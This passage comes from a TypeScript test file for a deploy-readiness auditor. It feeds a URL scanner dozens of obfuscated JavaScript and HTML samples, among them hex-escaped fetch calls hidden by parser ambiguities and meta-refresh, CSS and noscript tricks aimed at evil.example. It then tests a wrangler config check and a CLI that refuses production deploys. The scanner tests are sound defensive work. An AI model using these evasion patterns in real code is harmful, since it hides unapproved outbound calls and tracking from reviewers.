    'function outer() { const await = 1; const o = { a: cond ? async () => 1 : await / 2 }; fetch("\\x68ttps://example.net/x"); const z = 4 / 2; }',
    'function outer() { const await = 1; switch (k) { case async () => 1: await / 2; fetch("\\x68ttps://example.net/x"); const z = 4 / 2; } }',
    'const f = async () => () => 1\nawait /`/; fetch(`\\x68ttps://example.net/x`);',
    'const g = () => await / 2; fetch("\\x68ttps://example.net/x"); const z = 4 / 2;',
    'function* gen() { const g = () => yield / 2; fetch("\\x68ttps://example.net/x"); const z = 4 / 2; }',
    '"use strict"; function outer() { let await = 2; async function f() { function g(a = await / 2) {} fetch("\\x68ttps://example.net/x"); const z = 4 / 2; } }',
    '"use strict"; function outer() { let await = 2; async function f() { const g = function(a = await / 2) {}; fetch("\\x68ttps://example.net/x"); const z = 4 / 2; } }',
    '"use strict"; function outer() { let await = 2; async function f() { const o = { m(a = await / 2) {} }; fetch("\\x68ttps://example.net/x"); const z = 4 / 2; } }',
    '"use strict"; function outer() { let await = 2; async function f() { const o = { [k](a = await / 2) {} }; fetch("\\x68ttps://example.net/x"); const z = 4 / 2; } }',
    '"use strict"; function outer() { let await = 2; async function f() { class C { m(a = await / 2) {} } fetch("\\x68ttps://example.net/x"); const z = 4 / 2; } }',
    '"use strict"; function outer() { let await = 2; async function f() { class C { x = await / 2; } fetch("\\x68ttps://example.net/x"); const z = 4 / 2; } }',
    '"use strict"; function outer() { let await = 2; async function f() { class C { static x = await / 2; } fetch("\\x68ttps://example.net/x"); const z = 4 / 2; } }',
    '"use strict"; function outer() { let await = 2; async function f() { class C { static { await / 2 } } fetch("\\x68ttps://example.net/x"); const z = 4 / 2; } }',
    'let yield = 2; function* f() { function g(a = yield / 2) {} fetch("\\x68ttps://example.net/x"); const z = 4 / 2; }',
    '"use strict"; debugger\n/`/; fetch(`\\x68ttps://example.net/x`);',
    'import "./a.js"\n/`/; fetch(`\\x68ttps://example.net/x`);',
    'import { x } from "./a.js"\n/`/; fetch(`\\x68ttps://example.net/x`);',
    'export { x } from "./a.js"\n/`/; fetch(`\\x68ttps://example.net/x`);',
    'export * from "./a.js"\n/`/; fetch(`\\x68ttps://example.net/x`);',
    'export * as ns from "./a.js"\n/`/; fetch(`\\x68ttps://example.net/x`);',
    'const s = \'<svg><script><![CDATA[/*</script>*/fetch("\\\\x68ttps://example.net/x")]]></script></svg>\';',
    'const s = \'<svg><script><![CDATA["</script>";fetch("\\\\x68ttps://example.net/x")]]></script></svg>\';',
    'const s = \'<svg><script><![CDATA[//</script>\\nfetch("\\\\x68ttps://example.net/x")]]></script></svg>\';',
    'const s = \'<svg><script><x a="</script>">fetch("\\\\x68ttps://example.net/x")</script></svg>\';',
    'import { "a" as b } from "./a.js"\n/`/; fetch(`\\x68ttps://example.net/x`);',
    'export { "a" as b } from "./a.js"\n/`/; fetch(`\\x68ttps://example.net/x`);',
    'export { "a" as default } from "./a.js"\n/`/; fetch(`\\x68ttps://example.net/x`);',
    'export * as "ns" from "./a.js"\n/`/; fetch(`\\x68ttps://example.net/x`);',
    'import d, { "a" as b } from "./a.js"\n/`/; fetch(`\\x68ttps://example.net/x`);',
    'function o() { let await = 2; async function f() { class C { async(a = await / 2) {} } fetch("\\x68ttps://example.net/x"); const z = 4 / 2; } }',
    'function o() { let await = 2; async function f() { const x = { async(a = await / 2) {} }; fetch("\\x68ttps://example.net/x"); const z = 4 / 2; } }',
    'function o() { let await = 2; async function f() { class C { static(a = await / 2) {} } fetch("\\x68ttps://example.net/x"); const z = 4 / 2; } }',
    'function o() { let await = 2; async function f() { class C { static async(a = await / 2) {} } fetch("\\x68ttps://example.net/x"); const z = 4 / 2; } }',
    'function o() { let await = 2; async function f() { class C { static static(a = await / 2) {} } fetch("\\x68ttps://example.net/x"); const z = 4 / 2; } }',
    'function o() { let await = 2; async function f() { class C { set static(a = await / 2) {} } fetch("\\x68ttps://example.net/x"); const z = 4 / 2; } }',
    'function o() { let await = 2; async function f() { class C { set async(a = await / 2) {} } fetch("\\x68ttps://example.net/x"); const z = 4 / 2; } }',
    'function o() { let await = 2; async function f() { const x = { set async(a = await / 2) {} }; fetch("\\x68ttps://example.net/x"); const z = 4 / 2; } }',
    'function o() { let await = 2; async function f() { class C { static set async(a = await / 2) {} } fetch("\\x68ttps://example.net/x"); const z = 4 / 2; } }',
    'function o() { let await = 2; async function f() { class C { export(a = await / 2) {} } fetch("\\x68ttps://example.net/x"); const z = 4 / 2; } }',
    'function o() { let await = 2; async function f() { const x = { export(a = await / 2) {} }; fetch("\\x68ttps://example.net/x"); const z = 4 / 2; } }',
    'function o() { let await = 2; async function f() { class C { static export(a = await / 2) {} } fetch("\\x68ttps://example.net/x"); const z = 4 / 2; } }',
    'function o() { let await = 2; async function f() { class C { set export(a = await / 2) {} } fetch("\\x68ttps://example.net/x"); const z = 4 / 2; } }',
    'function o() { let await = 2; async function f() { class C { async\nexport(a = await / 2) {} } fetch("\\x68ttps://example.net/x"); const z = 4 / 2; } }',
    'async function f() { class C { a = () => {}\n[await /`/]() { fetch(`\\x68ttps://example.net/x`); } } }',
    'async function f() { class C { a = () => {}\nstatic [await /`/] = 1; } fetch(`\\x68ttps://example.net/x`); }',
    'async function f() { class C { a = () => {}\n[await /`/] = 1; } fetch(`\\x68ttps://example.net/x`); }',
    'async function f() { class C { a = async () => {}\n[await /`/]() { fetch(`\\x68ttps://example.net/x`); } } }',
    'function* f() { class C { a = () => {}\n[yield /`/]() { fetch(`\\x68ttps://example.net/x`); } } }',
    'async function f() { class C { a = x => y => {}\n[await /`/]() { fetch(`\\x68ttps://example.net/x`); } } }',
    'async function f() { class C { a = () => () => {}\n[await /`/]() { fetch(`\\x68ttps://example.net/x`); } } }',
    'async function f() { class C { a = x => async y => {}\n[await /`/]() { fetch(`\\x68ttps://example.net/x`); } } }',
    'async function f() { class C { a = x => y => z => {}\n[await /`/]() { fetch(`\\x68ttps://example.net/x`); } } }',
    'async function f() { class C { a = x => y => {}\nstatic [await /`/] = 1; } fetch(`\\x68ttps://example.net/x`); }',
    'async function f() { class C { a = x => 1 ? () => {} : () => {}\n[await /`/]() { fetch(`\\x68ttps://example.net/x`); } } }',
    'function* f() { class C { a = x => y => {}\n[yield /`/]() { fetch(`\\x68ttps://example.net/x`); } } }',
    'function o() { let await = 2; class C { a = async x => y => {}\n[await / 2]() { fetch("\\x68ttps://example.net/x"); const z = 4 / 2; } } }',
    'async function f() { const g = x => y => {}\nawait /`/; fetch(`\\x68ttps://example.net/x`); }',
    'function o() { let await = 2; const g = async x => y => {}\nawait / 2; fetch("\\x68ttps://example.net/x"); const z = 4 / 2; }',
    'function* f() { const g = x => y => {}\nyield /`/; fetch(`\\x68ttps://example.net/x`); }',
    'const f = async x => 1 ? y => {}\n: await /`/; fetch(`\\x68ttps://example.net/x`);',
    'const s = "<noscript><script>fetch(\\"\\\\x68ttps://example.net/x\\")</script></noscript>";',
    'const s = "<noscript><meta http-equiv=\\"refresh\\" content=\\"0;url=/&#9;/evil.example/\\"></noscript>";',
    'const s = "<noscript><meta http-equiv=refresh content=0;url=//evil.example/></noscript>";',
    'const s = "<noscript><style>a{b:url(\\\\2f\\\\2f evil.example/a.png)}</style></noscript>";',
    'const s = "<noscript><div style=\\"background:url(&#x2f;&#x2f;evil.example/a.png)\\"></div></noscript>";',
    'const s = "<noscript><meta alt=\\"</noscript>\\" http-equiv=refresh content=0;url=//evil.example/></noscript>";',
    'const s = "<noscript><div title=\\"</noscript><img src=//evil.example/x.png>\\"></div></noscript>";',
    'const s = "<meta http-equiv=refresh content=\\"0.5foo,url=//evil.example/\\">";',
    'async function f() { class C { a = 1 ? () => {}\n: await / 2; } fetch("\\x68ttps://example.net/x"); const z = 4 / 2; }',
    '"use strict"; async function f() { class C { static a = 1 ? () => {}\n: await / 2; } fetch("\\x68ttps://example.net/x"); const z = 4 / 2; }',
    'let a = () => {}\n, await; await / 2; fetch("\\x68ttps://example.net/x"); const z = 4 / 2;',
    'let a = 1 ? () => {}\n: 2, [await] = []; await / 2; fetch("\\x68ttps://example.net/x"); const z = 4 / 2;',
    'let a = x => y => {}\n, [await] = []; await / 2; fetch("\\x68ttps://example.net/x"); const z = 4 / 2;',
    'let a = 1 ? () => {}\n: () => {}\n, await; await / 2; fetch("\\x68ttps://example.net/x"); const z = 4 / 2;',
    'const s = "<meta name=\\"x\\x00http-equiv=refresh\\x00content=0.5foo,url=//evil.example/\\"><noscript><!--</noscript><meta name=\\"x\\" http-equiv=\\"refresh\\" content=\\"0.5foo,url=//evil.example/\\">";',
    'const s = `<noscript><!--</noscript a="><!--"><meta http-equiv=refresh content="0.5foo,url=//evil.example/">--></noscript>`;',
    'const s = `<noscript><!--</noscript =="><!--"><meta http-equiv=refresh content="0.5foo,url=//evil.example/">--></noscript>`;',
  ]) {
    expect(auditExternalUrls('main.js', jsCase, ["'self'"]).errors.some(err => err.includes('未核准外部網址'))).toBe(true)
  }
  expect(auditExternalUrls('main.js', 'const s = "&constructor;";', ["'self'"]).errors).toEqual([])
  expect(auditExternalUrls('vision-bundle.js', '"use strict"; function outer() { let await = 2; async function f() { function g(a = await / 2) {} fetch("\\x68ttps://www.googleapis.com/upload/v1/track"); const z = 4 / 2; } }', ["'self'", 'https://www.googleapis.com']).errors.some(err => err.includes('未預期的外部網址'))).toBe(true)
  expect(auditExternalUrls('vision-bundle.js', 'import "./a.js"\n/`/; fetch(`\\x68ttps://www.googleapis.com/upload/v1/track`);', ["'self'", 'https://www.googleapis.com']).errors.some(err => err.includes('未預期的外部網址'))).toBe(true)
  expect(auditExternalUrls('vision-bundle.js', 'export { "a" as b } from "./a.js"\n/`/; fetch(`\\x68ttps://www.googleapis.com/upload/v1/track`);', ["'self'", 'https://www.googleapis.com']).errors.some(err => err.includes('未預期的外部網址'))).toBe(true)
  expect(auditExternalUrls('vision-bundle.js', 'function o() { let await = 2; async function f() { class C { async(a = await / 2) {} } fetch("\\x68ttps://www.googleapis.com/upload/v1/track"); const z = 4 / 2; } }', ["'self'", 'https://www.googleapis.com']).errors.some(err => err.includes('未預期的外部網址'))).toBe(true)
  expect(auditExternalUrls('vision-bundle.js', 'function o() { let await = 2; async function f() { class C { export(a = await / 2) {} } fetch("\\x68ttps://www.googleapis.com/upload/v1/track"); const z = 4 / 2; } }', ["'self'", 'https://www.googleapis.com']).errors.some(err => err.includes('未預期的外部網址'))).toBe(true)
  expect(auditExternalUrls('vision-bundle.js', 'async function f() { class C { a = () => {}\n[await /`/]() { fetch(`\\x68ttps://www.googleapis.com/upload/v1/track`); } } }', ["'self'", 'https://www.googleapis.com']).errors.some(err => err.includes('未預期的外部網址'))).toBe(true)
  expect(auditExternalUrls('vision-bundle.js', 'async function f() { class C { a = x => y => {}\n[await /`/]() { fetch(`\\x68ttps://www.googleapis.com/upload/v1/track`); } } }', ["'self'", 'https://www.googleapis.com']).errors.some(err => err.includes('未預期的外部網址'))).toBe(true)
  expect(auditExternalUrls('vision-bundle.js', 'async function f() { class C { a = 1 ? () => {}\n: await / 2; } fetch("\\x68ttps://www.googleapis.com/upload/v1/track"); const z = 4 / 2; }', ["'self'", 'https://www.googleapis.com']).errors.some(err => err.includes('未預期的外部網址'))).toBe(true)
  expect(auditExternalUrls('vision-bundle.js', 'let a = () => {}\n, await; await / 2; fetch("\\x68ttps://www.googleapis.com/upload/v1/track"); const z = 4 / 2;', ["'self'", 'https://www.googleapis.com']).errors.some(err => err.includes('未預期的外部網址'))).toBe(true)
  expect(auditExternalUrls('vision-bundle.js', 'const s = "<meta name=\\"x\\x00http-equiv=refresh\\x00content=0.5foo,url=//www.googleapis.com/upload/v1/track\\"><noscript><!--</noscript><meta name=\\"x\\" http-equiv=\\"refresh\\" content=\\"0.5foo,url=//www.googleapis.com/upload/v1/track\\">";', ["'self'", 'https://www.googleapis.com']).errors.some(err => err.includes('未預期的外部網址'))).toBe(true)
  expect(auditExternalUrls('vision-bundle.js', 'const s = `<noscript><!--</noscript a="><!--"><meta http-equiv=refresh content="0.5foo,url=//www.googleapis.com/upload/v1/track">-->`;', ["'self'", 'https://www.googleapis.com']).errors.some(err => err.includes('未預期的外部網址'))).toBe(true)
  expect(auditExternalUrls('index.html', '<noscript><link rel="manifest" href="/manifest.json"></noscript>', ["'self'"], new Set(['index.html', 'manifest.json'])).warnings.some(warn => warn.includes('Web App Manifest'))).toBe(true)
  expect(auditExternalUrls('index.html', '<link =rel="manifest" href="/manifest.json">', ["'self'"], new Set(['index.html', 'manifest.json'])).warnings.some(warn => warn.includes('Web App Manifest'))).toBe(true)
  expect(auditExternalUrls('vision-bundle.js', 'const s = `<noscript><!--</noscript =="><!--"><meta http-equiv=refresh content="0.5foo,url=//www.googleapis.com/upload/v1/track">--></noscript>`;', ["'self'", 'https://www.googleapis.com']).errors.some(err => err.includes('未預期的外部網址'))).toBe(true)
  expect(auditExternalUrls('vision-bundle.js', 'const s = "<noscript><meta http-equiv=refresh content=0;url=/&#9;/www.googleapis.com/upload/v1/track></noscript>";', ["'self'", 'https://www.googleapis.com']).errors.some(err => err.includes('未預期的外部網址'))).toBe(true)
  expect(auditExternalUrls('vision-bundle.js', 'let a\nawait /`/; fetch(`\\x68ttps://www.googleapis.com/upload/v1/track`);', ["'self'", 'https://www.googleapis.com']).errors.some(err => err.includes('未預期的外部網址'))).toBe(true)
  expect(auditExternalUrls('vision-bundle.js', 'function outer() { const await = 1; const f = async () => () => await / 2; fetch("\\x68ttps://www.googleapis.com/upload/v1/track"); const z = 4 / 2; }', ["'self'", 'https://www.googleapis.com']).errors.some(err => err.includes('未預期的外部網址'))).toBe(true)
  expect(auditExternalUrls('main.js', 'let a\n= 1; const f = async () => cond ? await /x/ : 1; const g = async () => () =>\nawait / 2;', ["'self'"]).errors).toEqual([])

  const scratch = makeScratchDist()
  try {
    const mainPath = join(scratch.dist, 'main.js')
    const leaked = ['person', 'mail.test'].join('@')
    writeFileSync(mainPath, `${readFileSync(mainPath, 'utf8')}\n// ${leaked}\n`)
    rebuildSwMetadata(scratch.dist)
    const report = auditPreviewDist(scratch.dist)
    expect(report.ok).toBe(false)
    expect(report.errors.some(err => err.includes('non-example-email'))).toBe(true)
  } finally {
    scratch.cleanup()
  }
})

test('wrangler.jsonc 檢核攔截缺 previews、錯誤 assets 目錄與新增 Worker 計費入口', () => {
  const scratch = makeScratchDist()
  try {
    const cfgPath = join(scratch.base, 'wrangler.jsonc')
    writeFileSync(cfgPath, JSON.stringify({
      name: 'dance-stamp',
      compatibility_date: '2026-10-23',
      main: 'worker.js',
      build: { command: 'echo skip' },
      assets: { directory: './web', run_worker_first: true },
    }))
    const audit = auditWranglerConfig(scratch.base)
    expect(audit.errors.some(err => err.includes('build.command'))).toBe(true)
    expect(audit.errors.some(err => err.includes('assets.directory'))).toBe(true)
    expect(audit.errors.some(err => err.includes('previews'))).toBe(true)
    expect(audit.errors.some(err => err.includes('main Worker'))).toBe(true)
    expect(audit.errors.some(err => err.includes('run_worker_first'))).toBe(true)
  } finally {
    scratch.cleanup()
  }
})

test('CLI 支援 --check --json 與 --print-deploy-cmd，且拒絕未知或正式部署參數', () => {
  const cli = join(repoRoot, 'scripts/preview-ready.ts')
  const jsonRun = Bun.spawnSync([process.execPath, '--no-env-file', cli, '--check', '--json'], { cwd: repoRoot })
  expect(jsonRun.exitCode).toBe(0)
  const parsed = JSON.parse(jsonRun.stdout.toString())
  expect(parsed.ok).toBe(true)
  expect(parsed.errors).toEqual([])

  const cmdRun = Bun.spawnSync([process.execPath, '--no-env-file', cli, '--print-deploy-cmd'], { cwd: repoRoot })
  expect(cmdRun.exitCode).toBe(0)
  expect(cmdRun.stdout.toString()).toContain('npx wrangler versions upload --dry-run')
  expect(cmdRun.stdout.toString()).toContain('切勿使用 `wrangler deploy`')

  for (const forbidden of ['--deploy', '--prod', '--unknown-flag']) {
    const rejected = Bun.spawnSync([process.execPath, '--no-env-file', cli, forbidden], { cwd: repoRoot })
    expect(rejected.exitCode).toBe(1)
    expect(rejected.stderr.toString()).toContain('不執行正式部署')
  }

  expect(safeBranchAlias('259-preparation-v1')).toBe('pr-259-preparation-v1')
  expect(safeBranchAlias('chore/preview-deploy-readiness')).toBe('chore-preview-deploy-readiness')
  expect(safeBranchAlias('---')).toBe('preview-check')
})
